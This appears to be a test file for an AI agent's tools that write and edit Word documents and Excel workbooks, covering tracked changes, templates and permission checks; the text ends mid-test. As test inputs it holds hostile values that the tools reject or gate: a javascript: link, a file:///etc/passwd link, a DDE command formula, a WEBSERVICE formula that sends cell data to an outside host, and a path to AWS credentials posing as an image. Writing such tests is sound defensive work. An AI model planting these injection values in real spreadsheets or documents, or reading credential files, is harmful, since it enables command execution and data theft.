// write_document and edit_document (src/main/tools/documents.ts, src/main/office): Word documents and PDFs from
// Markdown, workbooks from rows, a company's template filled, tracked changes, and cells changed in a workbook that keeps
// the rest to the byte. The files that are changed were made by other programs (see office-read.js); where LibreOffice is
// installed it opens what is written here.
// Run: npm run build && node test/office-write.js
const { execFileSync, spawnSync } = require('node:child_process');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const projectDir = process.argv[2] || path.join(__dirname, '..');
const { check, done, same } = require('./support/check.js');
const { pdf } = require('./support/pdf.js');
const dist = (p) => require(path.join(projectDir, 'dist/main', p));
const { readFile } = dist('tools/fs.js');
const { writeDocument, editDocument, documentTools } = dist('tools/documents.js');
const { Zip } = dist('office/zip.js');
const { parse, els, first, attr, isEl, textIn, below } = dist('office/xml.js');
const { blocksOf } = dist('office/markdown.js');
const { decideApproval } = dist('agent/permissions.js');
const { ruleVerdict, compileRules } = dist('permissions/index.js');

const FIXTURES = path.join(__dirname, 'fixtures/office');
const tmp = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'oh-office-write-')));
const at = (name) => path.join(tmp, name);
let asked = [];
let changes = [];
let answer = async () => ({ ok: true });
let config = {};
let services = {};
const ctx = {
  cwd: tmp,
  sessionId: 's1',
  get config() {
    return config;
  },
  app: { service: (name) => services[name] },
  approve: async (name, detail, target, opts) => {
    asked.push({ name, detail, target, opts });
    return answer(name, detail);
  },
  beforeChange: (file, next) => void changes.push({ file, next }),
};
const run = async (tool, args) => {
  asked = [];
  changes = [];
  try {
    return (await tool.run(args, ctx)).content;
  } catch (err) {
    return `Error: ${err.message}`;
  }
};
const write = (args) => run(writeDocument, args);
const edit = (args) => run(editDocument, args);
const read = (file, args = {}) => run(readFile, { path: file, ...args });
/** A fixture under a name of its own in the test's folder, read as the tools ask */
const copy = async (name, as = name) => {
  fs.copyFileSync(path.join(FIXTURES, name), at(as));
  await read(as);
  return as;
};
const zipOf = (name) => Zip.read(fs.readFileSync(at(name)));
const has = (text, ...lines) => lines.filter((l) => !text.includes(l));
/** A 20 × 10 picture */
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAABQAAAAKCAYAAAC0VX7mAAAAFklEQVR42mNkYPhfz0BFwDhq4KiBAxAAQ8wK9d7iY6QAAAAASUVORK5CYII=', 'base64');

/** The paragraphs of a document once every tracked change is accepted, or rejected, as Word does it */
function settled(file, accept) {
  const [gone, stays] = accept ? ['w:del', 'w:ins'] : ['w:ins', 'w:del'];
  const text = (el) => els(el).map((k) => (k.tag === gone || k.tag === 'w:pPr' ? '' : k.tag === stays || !/^w:(t|delText)$/.test(k.tag) ? text(k) : textIn(k))).join('');
  const out = [];
  let open = '';
  for (const p of below(parse(zipOf(file).text('word/document.xml')), 'w:p')) {
    open += text(p);
    // A paragraph whose end is gone runs on into the next one
    if (first(p, 'w:pPr', 'w:rPr', gone)) continue;
    out.push(open);
    open = '';
  }
  return out;
}

const REPORT = `# Quarterly report

Sales are **up** by *3%* in ~~two~~ \`three\` regions, see [the list](https://example.com/a?b=1&c=2).[^1]
A second line.

## Numbers & "signs" <here>

| Region | Units |
|---|--:|
| North \\| West | 1,200 |
| South | 900 |

1. First
2. Second
   - inner
3. Third

- [ ] to do
- [x] done

> A quote

\`\`\`
code <b>
  more
\`\`\`

![A blue field](blue.png)

<!-- pagebreak -->

### End

[^1]: Of the *price list*.
`;

(async () => {
  fs.writeFileSync(at('blue.png'), PNG);

  // ---- 1. Markdown ----
  const kinds = (md) => blocksOf(md).map((b) => b.is + (b.items ? b.items.length : ''));
  check('1: the blocks of a text', same(kinds(REPORT), ['heading', 'text', 'heading', 'table', 'list3', 'list2', 'quote', 'code', 'text', 'page', 'heading']), kinds(REPORT));
  const words = (md) => blocksOf(md)[0].text.map((s) => [s.text, ...Object.keys(s).filter((k) => k !== 'text')].join(':'));
  check('1: snake_case, 2 * 3 * 4 and \\*stars\\* are text', words('snake_case_x 2 * 3 * 4 \\*a\\*').join('') === 'snake_case_x 2 * 3 * 4 *a*', words('snake_case_x 2 * 3 * 4 \\*a\\*'));
  check('1: a link that is no web address is only its words', same(words('[x](javascript:alert(1)) [y](file:///etc/passwd)'), ['x', ' ', 'y']), words('[x](javascript:alert(1)) [y](file:///etc/passwd)'));
  const started = Date.now();
  blocksOf(`${'*a '.repeat(3000)}\n\n${'[a'.repeat(3000)}\n\n${'> '.repeat(500)}x\n\n${'- '.repeat(500)}x`);
  check('1: a text made to take long does not', Date.now() - started < 3000, Date.now() - started);

  // ---- 2. A new Word document ----
  let out = await write({ path: 'report.docx', content: REPORT });
  check('2: write_document says what it made, and asked as a write of that file', out.startsWith(`Created ${at('report.docx')} (Word document, `) && asked.length === 1 && asked[0].name === 'write_document' && asked[0].target === at('report.docx') && changes[0].file === at('report.docx') && changes[0].next.equals(fs.readFileSync(at('report.docx'))), { out, asked });
  out = await read('report.docx');
  let missing = has(
    out,
    '# Quarterly report\n',
    'Sales are up by 3% in ~~two~~ three regions, see [the list](https://example.com/a?b=1&c=2).[^1] A second line.\n[^1]: Of the price list.',
    '## Numbers & "signs" <here>',
    '| North \\| West | 1,200 |',
    '1. First\n2. Second\n  - inner\n3. Third\n- ☐ to do\n- ☑ done\nA quote\ncode <b>\n  more',
    '[image 1: A blue field]',
    '### End',
    '[Footer: 1 / 1]',
  );
  check('2: it reads back as what was written, with page numbers in its footer', !missing.length, { missing, out });
  let zip = zipOf('report.docx');
  let doc = zip.text('word/document.xml');
  check('2: headings are the headings of Word, the table repeats its head on each page, the page break starts a page', /<w:pStyle w:val="Heading1"\/>/.test(doc) && /<w:tblHeader\/>/.test(doc) && /<w:pStyle w:val="Heading3"\/><w:pageBreakBefore\/>/.test(doc));
  check('2: bold, italic, struck out', /<w:b\/><\/w:rPr><w:t xml:space="preserve">up</.test(doc) && /<w:i\/><\/w:rPr><w:t xml:space="preserve">3%</.test(doc) && /<w:strike\/><\/w:rPr><w:t xml:space="preserve">two</.test(doc));
  check('2: every part is in the list of types, every relationship points to a part', zip.names().every((n) => /\.(rels|png)$|Content_Types/.test(n) || zip.text('[Content_Types].xml').includes(`PartName="/${n}"`)) && [...zip.text('word/_rels/document.xml.rels').matchAll(/Target="\/([^"]+)"/g)].every((m) => zip.has(m[1])), zip.names());

  // ---- 3. A company's own document ----
  const template = await copy('letter-template.docx');
  out = await write({ path: 'letter.docx', template, content: '## Offer\n\nWe offer:\n\n| Item | EUR |\n|---|--:|\n| Bolt | 12 |', values: { name: 'Dr. Müller & Co', date: '4 March 2026', Sum: 1200, number: 'A-7' } });
  check('3: the places without a value are named', out.endsWith('No value was given for {{sender}}; that is still in the text.'), out);
  out = await read('letter.docx');
  missing = has(out, '[Header: Northwind Ltd, confidential]\n[Footer: Letter A-7]', 'Dear Dr. Müller & Co,\n## Offer\nWe offer:\n', '| Bolt | 12 |', 'Yours, {{sender}}', '| Date | 4 March 2026 |', '| Sum | 1200 |');
  check('3: header, footer, a name cut in two by its look, a table: filled; content stands where the template says', !missing.length, { missing, out });
  zip = zipOf('letter.docx');
  const was = zipOf(template);
  check('3: the template keeps its own look: its styles are there as they were', was.text('word/styles.xml').match(/<w:style [^]*?<\/w:style>/g).every((s) => zip.text('word/styles.xml').includes(s)));
  check('3: the name stays bold, as the template has it', /<w:b\/><\/w:rPr><w:t xml:space="preserve">Dr\. Müller &amp; Co</.test(zip.text('word/document.xml')), zip.text('word/document.xml').slice(0, 3000));
  check('3: the template itself is as it was', fs.readFileSync(at(template)).equals(fs.readFileSync(path.join(FIXTURES, template))));
  await copy('pandoc.docx');
  out = await write({ path: 'plain.docx', template: 'pandoc.docx', content: '# New\n\nText' });
  out = await read('plain.docx');
  check('3: without {{content}} the text takes the place of the template\'s', /# New\nText$/.test(out) && !out.includes('goods'), out);
  await copy('openpyxl.xlsx');
  out = await write({ path: 'x.docx', template: 'openpyxl.xlsx', content: 'x' });
  check('3: a workbook is no template for a document', out === `Error: ${at('x.docx')} cannot be used as a template for a Word document: it is another kind of file.` && !fs.existsSync(at('x.docx')), out);

  // ---- 4. Tracked changes ----
  const EDITS = [
    { old_text: 'within 30 days', new_text: 'within 45 days' },
    { old_text: 'delivers goods within', new_text: 'delivers products within' },
    { old_text: 'EUR 1,200 for each', new_text: 'EUR 1,300 for each' },
    { old_text: 'Pack the goods', new_text: '' },
    { old_text: 'Tell the buyer', new_text: 'Tell the buyer\nKeep a copy' },
    { old_text: '12.50', new_text: '13.00' },
    { old_text: '# Scope', new_text: '# Scope\nNew text under the heading.' },
    { old_text: 'Signed on 4 March', new_text: 'Agreed.\nSigned on 5 March' },
    { old_text: '[the price list](https://example.com/prices)', new_text: '[our price list](https://example.com/prices)' },
  ];
  for (const name of ['pandoc.docx', 'libreoffice.docx']) {
    await copy(name, `t-${name}`);
    const before = zipOf(`t-${name}`);
    // What somebody else proposed is settled the same way, so the comparison starts from there
    const [yes, no] = [settled(`t-${name}`, true), settled(`t-${name}`, false)];
    out = await edit({ path: `t-${name}`, edits: EDITS });
    check(`4: ${name}: nine changes, as tracked ones, asked as an edit with the text before and after`, /^Edited .*\(9 places, as tracked changes by .+, to accept or reject in Word\)$/.test(out) && asked[0].name === 'edit_document' && asked[0].detail.startsWith(`${at(`t-${name}`)}\n--- old\nwithin 30 days\n`) && asked[0].detail.includes('\n+++ new\nwithin 45 days\n'), { out, asked });
    check(`4: ${name}: rejected, it is the document from before`, same(settled(`t-${name}`, false), no), { got: settled(`t-${name}`, false), no });
    const want = yes.join('\n').replace('30 days', '45 days').replace('goods within', 'products within').replace('1,200', '1,300').replace('Pack the goods\n', '').replace('Tell the buyer', 'Tell the buyer\nKeep a copy').replace('12.50', '13.00').replace('\nScope', '\nScope\nNew text under the heading.').replace('Signed on 4', 'Agreed.\nSigned on 5').replace('the price list', 'our price list');
    check(`4: ${name}: accepted, it has every change`, settled(`t-${name}`, true).join('\n') === want, { got: settled(`t-${name}`, true), want });
    const after = zipOf(`t-${name}`);
    const other = before.names().filter((n) => n !== 'word/document.xml');
    check(`4: ${name}: every other part is the same to the byte`, same(after.names().sort(), before.names().sort()) && other.every((n) => before.read(n).equals(after.read(n))), other.filter((n) => !before.read(n).equals(after.read(n))));
    const ids = [...after.text('word/document.xml').matchAll(/<w:(?:ins|del) [^>]*w:id="(\d+)" w:author="(?!Ann|Ben)/g)].map((m) => m[1]);
    check(`4: ${name}: only the words that differ are marked, each change has a number of its own`, new Set(ids).size === ids.length && /<w:delText xml:space="preserve">30<\/w:delText>/.test(after.text('word/document.xml')) && !/<w:ins [^>]*[^/]>(?:(?!<\/w:ins>)[^])*<w:ins /.test(after.text('word/document.xml')), ids);
  }
  out = await edit({ path: 't-pandoc.docx', edits: [{ old_text: 'below it', new_text: 'under it' }], track: false });
  check('4: track: false changes it at once', /\(1 place\)$/.test(out) && settled('t-pandoc.docx', false).includes('under it'), out);
  await copy('pandoc.docx', 'no.docx');
  const size = fs.readFileSync(at('no.docx'));
  const refused = {
    'wares within': /is not in it/,
    'Send them\nby road': /old_text goes over several paragraphs/,
    b: /is in it \d+ times\. Give more/,
    '{++goods++}': /without the marks of tracked changes/,
  };
  for (const [old_text, why] of Object.entries(refused)) {
    out = await edit({ path: 'no.docx', edits: [{ old_text: 'Bolt', new_text: 'Screw' }, { old_text, new_text: 'x' }] });
    check(`4: "${old_text.replace('\n', '\\n')}": says why, and nothing is changed`, why.test(out) && !asked.length && fs.readFileSync(at('no.docx')).equals(size), out);
  }
  out = await edit({ path: 'no.docx', edits: [{ old_text: 'Send them\nby road', new_text: 'Bring them\nby ship' }] });
  check('4: several paragraphs changed to as many are a change in each', settled('no.docx', true).join('\n').includes('Bring them\nby ship\nby rail'), out);
  const lock = zipOf('no.docx');
  lock.set('word/settings.xml', lock.text('word/settings.xml').replace(/(<w:settings[^>]*>)/, '$1<w:documentProtection w:edit="readOnly" w:enforcement="1"/>'));
  fs.writeFileSync(at('locked.docx'), lock.bytes());
  await read('locked.docx');
  check('4: one that is protected in Word stays as it is', /it is protected against changes/.test(await edit({ path: 'locked.docx', edits: [{ old_text: 'Bolt', new_text: 'x' }] })));

  // ---- 5. A new workbook ----
  const SHEETS = [
    { name: 'Sales', rows: [['Region', 'Date', 'Amount', 'Share'], ['North', '2026-01-31', 1200.5, '=C2/SUM(C$2:C$3)'], ['South & "East"', '2026-02-28 13:30', 900, '=C3/SUM(C$2:C$3)'], ["'=text", null, true]], columns: [null, null, { format: '#,##0.00' }, { format: '0.0%', width: 9 }] },
    { name: "It's", rows: [['Only one row']] },
  ];
  out = await write({ path: 'sales.xlsx', sheets: SHEETS });
  check('5: a workbook, and that its formulas have no results yet', out.startsWith(`Created ${at('sales.xlsx')} (Excel workbook, `) && out.endsWith('\n2 formulas have no result until Excel opens the file and works them out.'), out);
  out = await read('sales.xlsx');
  missing = has(out, 'A2: North | B2: 2026-01-31 | C2: 1,200.50 | D2: ? (=C2/SUM(C$2:C$3))', 'A3: South & "East" | B3: 2026-02-28 13:30 | C3: 900.00', 'A4: =text | C4: TRUE', '"It\'s" A1:A1');
  check('5: numbers, dates, formulas, true and text, each as what it is', !missing.length, { missing, out });
  const sheet = zipOf('sales.xlsx').text('xl/worksheets/sheet1.xml');
  check('5: the head stays in view, columns are as wide as asked or as what they hold', /<pane ySplit="1" topLeftCell="A2"/.test(sheet) && /<col min="4" max="4" width="9"/.test(sheet) && !/<pane/.test(zipOf('sales.xlsx').text('xl/worksheets/sheet2.xml')), sheet.slice(0, 900));
  const bad = {
    '=SUM(A1': /not closed/, '=SUM(A1;A2)': /parted with commas/, "=cmd|' /C calc'!A0": /another program/, '=WEBSERVICE("https://x.example/"&A1)': /asks the web/, "='[Other.xlsx]S'!A1": /another workbook/, '=LET(x,1,x)': /uses LET, which cannot be written/, '=A1+': /not a whole formula/,
  };
  for (const [f, why] of Object.entries(bad)) {
    out = await write({ path: 'bad.xlsx', sheets: [{ rows: [['x'], [f]] }] });
    check(`5: ${f} is not written: Excel would call the file broken, or ask others for it`, why.test(out) && out.includes('Sheet1!A2') && !fs.existsSync(at('bad.xlsx')), out);
  }
  out = await write({ path: 'bad.xlsx', sheets: [{ name: 'a/b', rows: [] }] });
  check('5: a name that no sheet can have', /cannot be a sheet's name/.test(out), out);
  await write({ path: 'lists.xlsx', sheets: [{ header: false, rows: [[3, '=SORT(A1:A2)', '=SUM(A1:A2)', '=STDEV.S(A1:A2)'], [1]] }] });
  const lists = zipOf('lists.xlsx');
  check('5: a function newer than the format has its long name in the file, and one that gives a list says so', /<c r="B1" cm="1"><f t="array" ref="B1">_xlfn\._xlws\.SORT\(A1:A2\)</.test(lists.text('xl/worksheets/sheet1.xml')) && /<f>_xlfn\.STDEV\.S\(/.test(lists.text('xl/worksheets/sheet1.xml')) && lists.has('xl/metadata.xml') && (await read('lists.xlsx')).includes('=STDEV.S(A1:A2)'), lists.text('xl/worksheets/sheet1.xml'));

  // ---- 6. Cells of a workbook that is there ----
  const CELLS = [
    { cell: 'C2', value: 15 },
    { cell: 'A5', rows: [['West', '2026-03-07', 4, 2.5, '=C5*D5']] },
    { sheet: 'rates', cell: 'B1', value: 0.2 },
    { cell: 'Empty!B3', value: 'hello & <you>' },
    { cell: 'A8', value: null },
    { cell: 'J30', rows: [[1, 2], [3]], format: '0.00' },
  ];
  for (const name of ['openpyxl.xlsx', 'libreoffice.xlsx']) {
    await copy(name, `c-${name}`);
    const before = zipOf(`c-${name}`);
    out = await edit({ path: `c-${name}`, cells: CELLS });
    check(`6: ${name}: the card says what the cells hold before and after`, asked[0].name === 'edit_document' && asked[0].detail.includes('\n--- old\nSales!C2: 12\n') && asked[0].detail.includes('Sales!E5: =C5*D5') && asked[0].detail.includes('Sales!A8: (empty)'), asked);
    out = await read(`c-${name}`, { range: 'A1:K31' });
    missing = has(out, 'C2: 15', 'A5: West | B5: 2026-03-07', 'D5: 2.50 EUR | E5: ? (=C5*D5)', 'B3: 2026-03-05', 'D3: 1,200.00 EUR', 'J30: 1.00 | K30: 2.00', 'J31: 3.00', 'E2: ? (=C2*D2)', '[comment on E2');
    check(`6: ${name}: the new values, in the look of the row above; the rest as it was; no result that may be wrong now`, !missing.length && !out.includes('A note'), { missing, out });
    const after = zipOf(`c-${name}`);
    const touched = /^xl\/(worksheets\/sheet\d+\.xml|styles\.xml|sharedStrings\.xml|workbook\.xml|calcChain\.xml|_rels\/workbook\.xml\.rels)$|Content_Types/;
    check(`6: ${name}: charts, comments and all else are the same to the byte`, before.names().filter((n) => !touched.test(n)).every((n) => before.read(n).equals(after.read(n))) && !after.has('xl/calcChain.xml'));
    const cell = (z, ref) => new RegExp(`<c r="${ref}"[^]*?(?:</c>|/>)`).exec(z.text('xl/worksheets/sheet1.xml'))?.[0];
    check(`6: ${name}: a cell that was not named is the same text in the file`, ['A2', 'B3', 'D3', 'D8'].every((ref) => cell(before, ref) && cell(before, ref) === cell(after, ref)), ['A2', 'B3', 'D3', 'D8'].map((r) => [cell(before, r), cell(after, r)]));
  }
  const sharing = zipOf('c-openpyxl.xlsx');
  const base = sharing.text('xl/worksheets/sheet1.xml');
  const put = (name, xml, more = (z) => z) => {
    const z = zipOf('c-openpyxl.xlsx');
    z.set('xl/worksheets/sheet1.xml', xml);
    more(z);
    fs.writeFileSync(at(name), z.bytes());
    return read(name);
  };
  const data = (inside, after = '') => base.replace(/<sheetData>[^]*<\/sheetData>/, () => `<sheetData>${inside}</sheetData>${after}`);
  await put('shared.xlsx', data('<row r="1" spans="1:2"><c r="A1"><v>1</v></c><c r="B1"><f t="shared" ref="B1:B3" si="0">A1*$A$1</f><v>1</v></c></row><row r="2"><c r="A2"><v>2</v></c><c r="B2"><f t="shared" si="0"/><v>2</v></c></row><row r="3"><c r="B3"><f t="shared" si="0"/><v>0</v></c></row>'));
  await edit({ path: 'shared.xlsx', cells: [{ cell: 'B1', value: 7 }] });
  out = await read('shared.xlsx');
  check('6: a formula that others share is overwritten: they keep theirs, and their results', out.includes('B1: 7') && out.includes('B2: 2 (=A2*$A$1)') && out.includes('B3: 0 (=A3*$A$1)'), out);
  await put('merged.xlsx', data('<row r="1"><c r="A1"><v>1</v></c><c r="B1"/></row><row r="2"><c r="D2"><f t="array" ref="D2:D3">A1:A2</f><v>1</v></c></row>', '<mergeCells count="1"><mergeCell ref="A1:B1"/></mergeCells>'));
  check('6: a cell that merged ones hide', /inside of merged cells\. Write to A1/.test(await edit({ path: 'merged.xlsx', cells: [{ cell: 'B1', value: 1 }] })));
  check('6: a part of an array formula', /part of the array formula over D2:D3/.test(await edit({ path: 'merged.xlsx', cells: [{ cell: 'D3', value: 1 }] })));
  await put('protected.xlsx', data('<row r="1"><c r="A1"><v>1</v></c></row>', '<sheetProtection sheet="1"/>'));
  check('6: a sheet that is protected', /is protected\. Ask the user to lift/.test(await edit({ path: 'protected.xlsx', cells: [{ cell: 'A1', value: 1 }] })));
  await put('empty.xlsx', base.replace(/<sheetData>[^]*<\/sheetData>/, '<sheetData/>'));
  await edit({ path: 'empty.xlsx', cells: [{ cell: 'B2', value: 'first' }] });
  check('6: a sheet with nothing in it', (await read('empty.xlsx')).includes('B2: first'));
  for (const [cells, why] of [[[{ cell: 'B', value: 1 }], /"B" is not a cell/], [[{ cell: 'B1' }], /has no value\. null empties it/], [[{ sheet: 'Nope', cell: 'B1', value: 1 }], /has no sheet "Nope"\. Its sheets: Sales, Rates, Empty/], [[{ cell: 'XFD1', rows: [[1, 2]] }], /past the end/]]) {
    out = await edit({ path: 'c-openpyxl.xlsx', cells });
    check(`6: ${JSON.stringify(cells[0])}: says what is wrong`, why.test(out), out);
  }
  out = await write({ path: 'invoice-template.xlsx', sheets: [{ name: 'Invoice {{no}}', rows: [['For {{name}}', '{{date}}'], ['Sum', '{{sum}}'], ['Tax', '=B2*0.2'], ['{{left}}']] }] });
  await read('invoice-template.xlsx');
  out = await write({ path: 'invoice.xlsx', template: 'invoice-template.xlsx', values: { name: 'Ann & Co', date: '2026-03-04', sum: 1200 }, cells: [{ cell: 'A6', value: 'Thank you' }] });
  check('6: a workbook as a template: what has no value is named', out.includes('No value was given for {{left}}'), out);
  out = await read('invoice.xlsx');
  missing = has(out, 'A1: For Ann & Co | B1: 2026-03-04', 'A2: Sum | B2: 1200', 'B3: ? (=B2*0.2)', 'A6: Thank you');
  check('6: … a number stays a number and a date a date', !missing.length && /<c r="B2"[^>]*><v>1200<\/v><\/c>/.test(zipOf('invoice.xlsx').text('xl/worksheets/sheet1.xml')), { missing, out });
  // A table, as Excel has them: it grows with a row written under it
  const table = '<table xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" id="1" name="T" displayName="T" ref="A1:B2"><autoFilter ref="A1:B2"/><tableColumns count="2"><tableColumn id="1" name="Name"/><tableColumn id="2" name="Qty"/></tableColumns></table>';
  await put('table.xlsx', data('<row r="1"><c r="A1" t="inlineStr"><is><t>Name</t></is></c><c r="B1" t="inlineStr"><is><t>Qty</t></is></c><c r="D1"><f>SUM(T[Qty])</f></c></row><row r="2"><c r="A2" t="inlineStr"><is><t>a</t></is></c><c r="B2"><v>1</v></c></row>'), (z) => {
    z.set('xl/tables/table1.xml', table);
    z.set('xl/worksheets/_rels/sheet1.xml.rels', '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/table" Target="../tables/table1.xml"/></Relationships>');
  });
  await edit({ path: 'table.xlsx', cells: [{ cell: 'A3', rows: [['b', 2], ['c', 3]] }, { cell: 'A1', value: 'Who' }] });
  const grown = zipOf('table.xlsx').text('xl/tables/table1.xml');
  check('6: a table grows by the rows under it, and its columns are called what their head says', /ref="A1:B4"><autoFilter ref="A1:B4"/.test(grown) && /name="Who"/.test(grown), grown);
  check('6: a column that formulas name is not renamed behind their back', /formulas use the column "Qty"/.test(await edit({ path: 'table.xlsx', cells: [{ cell: 'B1', value: 'Units' }] })));

  // ---- 7. What a write asks and refuses ----
  fs.copyFileSync(path.join(FIXTURES, 'pandoc.docx'), at('unread.docx'));
  const there = fs.readFileSync(at('unread.docx'));
  out = await write({ path: 'unread.docx', content: 'x' });
  check('7: a file that was not read is not replaced', out.endsWith('unread.docx exists and you have not read it. Read it first, or write to another name.') && fs.readFileSync(at('unread.docx')).equals(there), out);
  check('7: … nor changed', /you have not read it/.test(await edit({ path: 'unread.docx', edits: [{ old_text: 'Bolt', new_text: 'x' }] })));
  await read('unread.docx');
  answer = async () => (fs.appendFileSync(at('unread.docx'), ' '), { ok: true });
  out = await edit({ path: 'unread.docx', edits: [{ old_text: 'Bolt', new_text: 'x' }] });
  check('7: it changed while the card waited: nothing is written', /changed on disk since you read it/.test(out) && !changes.length, out);
  answer = async () => ({ ok: false, message: 'The user said no.' });
  out = await write({ path: 'never.docx', content: 'x' });
  check('7: the user says no: nothing is written', out === 'The user said no.' && !fs.existsSync(at('never.docx')) && !changes.length, out);
  answer = async () => ({ ok: true });
  config = { permissions: { deny: ['Read(//**/blue.png)', 'Read(letter-*)'] } };
  out = [await write({ path: 'p.docx', content: '![x](blue.png)' }), await write({ path: 'p.docx', template, content: 'x' })];
  check('7: a deny rule for reading holds for a picture and a template', out.every((o) => /^Not permitted: the user's deny rule Read/.test(o)) && !fs.existsSync(at('p.docx')), out);
  config = { permissions: { ask: ['Read(blue.png)'] } };
  answer = async (name) => (name === 'read_file' ? { ok: false, message: 'No to that picture.' } : { ok: true });
  out = await write({ path: 'p.docx', content: '![x](blue.png)' });
  check('7: an ask rule asks', out === 'No to that picture.' && asked[0].name === 'read_file' && asked[0].opts.alwaysAsk === true, { out, asked });
  config = {};
  fs.mkdirSync(at('.aws'));
  fs.writeFileSync(at('.aws/credentials'), 'aws_secret_access_key=x');
  out = await write({ path: 'p.docx', content: '![x](.aws/credentials)' });
  check('7: a secret named as a picture asks as a read of it', out === 'No to that picture.' && asked[0].target === at('.aws/credentials'), { out, asked });
  answer = async () => ({ ok: true });
  out = await write({ path: 'p.docx', content: '![x](https://example.com/a.png)' });
  check('7: a picture on the web is not fetched', /pictures are not fetched/.test(out), out);
  check('7: a picture that is none', /credentials is not a PNG, JPEG or GIF picture/.test(await write({ path: 'p.docx', content: '![x](.aws/credentials)' })));
  for (const [args, why] of [[{ path: 'a.txt', content: 'x' }, /not \.txt/], [{ path: 'a.docx' }, /content is missing/], [{ path: 'a.xlsx', content: '# x' }, /made from sheets/], [{ path: 'a.xlsx' }, /sheets is missing/], [{ path: 'a.docx', content: 'x', values: { a: 1 } }, /none is given/], [{ path: 'a.pptx', content: 'x' }, /not \.pptx/]]) {
    out = await write(args);
    check(`7: ${JSON.stringify(args)}: says what to do`, why.test(out), out);
  }

  await copy('slides.pptx');
  for (const [file, why] of [['slides.pptx', /can be read but are not changed here/], ['a.txt', /edit_file changes a text file/], ['old.doc', /in the new format first/], ['gone.docx', /does not exist/]]) {
    out = await edit({ path: file, edits: [{ old_text: 'a', new_text: 'b' }] });
    check(`7: edit_document on ${file}: says what to do`, why.test(out), out);
  }

  // What the card says besides the change
  await copy('pandoc.docx', 'contract.docx');
  const note = () => asked[0]?.opts?.note ?? '';
  out = await edit({ path: 'contract.docx', edits: [{ old_text: 'the', new_text: 'that', all: true }] });
  const n = Number(/\((\d+) places/.exec(out)?.[1]);
  check('7: the card says how many places change when it is more than one', n > 1 && note() === `Changes ${n} places.`, { out, asked });
  await edit({ path: 'contract.docx', edits: [{ old_text: 'Pack the goods', new_text: 'Pack it all' }] });
  check('7: … and nothing of a single one', note() === '', asked);
  const open = async (lock, file, args) => {
    fs.writeFileSync(at(lock), 'x');
    const said = await args(file);
    fs.rmSync(at(lock));
    return [note(), said];
  };
  const change = (file) => edit({ path: file, edits: [{ old_text: 'Signed on', new_text: 'Signed on or before' }] });
  const cell = (file) => edit({ path: file, cells: [{ cell: 'A1', value: 'x' }] });
  await copy('openpyxl.xlsx', 'contracts.xlsx');
  for (const [lock, file, how, app] of [['~$ntract.docx', 'contract.docx', change, 'Word'], ['.~lock.contract.docx#', 'contract.docx', change, 'LibreOffice'], ['~$contracts.xlsx', 'contracts.xlsx', cell, 'Excel'], ['~$contract.docx', 'contract.docx', (f) => write({ path: f, content: 'x' }), 'Word']]) {
    await copy(file.endsWith('x') && app === 'Excel' ? 'openpyxl.xlsx' : 'pandoc.docx', file);
    const [card, said] = await open(lock, file, how);
    check(`7: ${lock} beside it: the card and the answer say that ${file} is open in ${app}`, card.endsWith(`Open in ${app}: saving it there would undo this change.`) && said.includes(`The file is open in ${app}. Tell the user`), { card, said });
  }
  await copy('pandoc.docx', 'contract.docx');
  check('7: … not when it is another one that is', same((await open('~$tract.docx', 'contract.docx', change))[0], ''));

  // A document is replaced only by an agent that has read all of it
  await write({ path: 'b.xlsx', sheets: [{ name: 'Sales', rows: [['a', 1]] }, { name: 'Rates', rows: [['b', 2]] }, { name: 'Archive', rows: [['c', 3], ['d', 4]] }] });
  const book = zipOf('b.xlsx');
  book.set('xl/workbook.xml', book.text('xl/workbook.xml').replace('name="Archive"', 'name="Archive" state="hidden"'));
  fs.writeFileSync(at('b.xlsx'), book.bytes());
  const sheets = [{ name: 'New', rows: [['x', 1]] }];
  out = await write({ path: 'b.xlsx', sheets });
  check('7: a workbook that changed since is not replaced', /changed on disk since you read it/.test(out) && !asked.length, out);
  await read('b.xlsx', { sheet: 'Sales' });
  out = await write({ path: 'b.xlsx', sheets });
  check('7: … nor one of which one sheet was read: it says which are left, and the ways on', /^Error: Not written: this replaces the whole workbook .*b\.xlsx, and you have not read "Rates", "Archive"\. Read the rest first, change it with edit_document, or write to another name\.$/.test(out) && !asked.length && zipOf('b.xlsx').has('xl/worksheets/sheet2.xml'), out);
  await read('b.xlsx', { sheet: 'Rates' });
  await read('b.xlsx', { sheet: 'Archive', range: 'A1:C1' });
  check('7: … nor with a part of a sheet', /not read row 2 of "Archive"\./.test(await write({ path: 'b.xlsx', sheets })), out);
  await read('b.xlsx', { sheet: 'Archive' });
  answer = async () => ({ ok: false, message: 'No.' });
  out = await write({ path: 'b.xlsx', sheets });
  check('7: … once all was read the card says what goes', out === 'No.' && note() === 'Replaces the file: 3 sheets, one hidden.' && asked[0].detail.endsWith('\nReplaces the file: 3 sheets, one hidden.'), asked);
  answer = async () => ({ ok: true });
  await edit({ path: 'b.xlsx', cells: [{ cell: 'A300', value: 'x' }] });
  out = await write({ path: 'b.xlsx', sheets });
  check('7: … and the answer too, also after a change of its own', /^Wrote .*\nReplaced the file that was there: 3 sheets, one hidden\.$/.test(out), out);
  out = await write({ path: 'b.xlsx', sheets });
  check('7: … what it wrote itself it has seen', /^Wrote .*\nReplaced the file that was there: 1 sheet\.$/.test(out) && note() === 'Replaces the file: 1 sheet.', { out, asked });

  const long = Array.from({ length: 900 }, (_, i) => `Line ${i} of a contract that goes on for a good many pages, and then some.`).join('\n\n');
  await write({ path: 'long.docx', content: long });
  fs.copyFileSync(at('long.docx'), at('long2.docx'));
  await read('long2.docx', { offset: 400 });
  check('7: a document read from the middle on is not replaced', /you have read only a part of its \d+ lines/.test(await write({ path: 'long2.docx', content: 'x' })));
  let said = await read('long2.docx');
  const next = Number(/continue with offset=(\d+)/.exec(said)?.[1]);
  out = await write({ path: 'long2.docx', content: 'x' });
  check('7: … nor one of which the first lines were read', next > 1 && out.includes(`you have read only the first ${next - 1} of its `), out);
  await edit({ path: 'long2.docx', edits: [{ old_text: 'Line 1 of a contract', new_text: '' }], track: false });
  check('7: … nor after a change of it', /you have read only a part of its/.test(await write({ path: 'long2.docx', content: 'x' })));
  for (let from = 1; from; from = Number(/continue with offset=(\d+)/.exec(said)?.[1])) said = await read('long2.docx', { offset: from });
  out = await write({ path: 'long2.docx', content: 'x' });
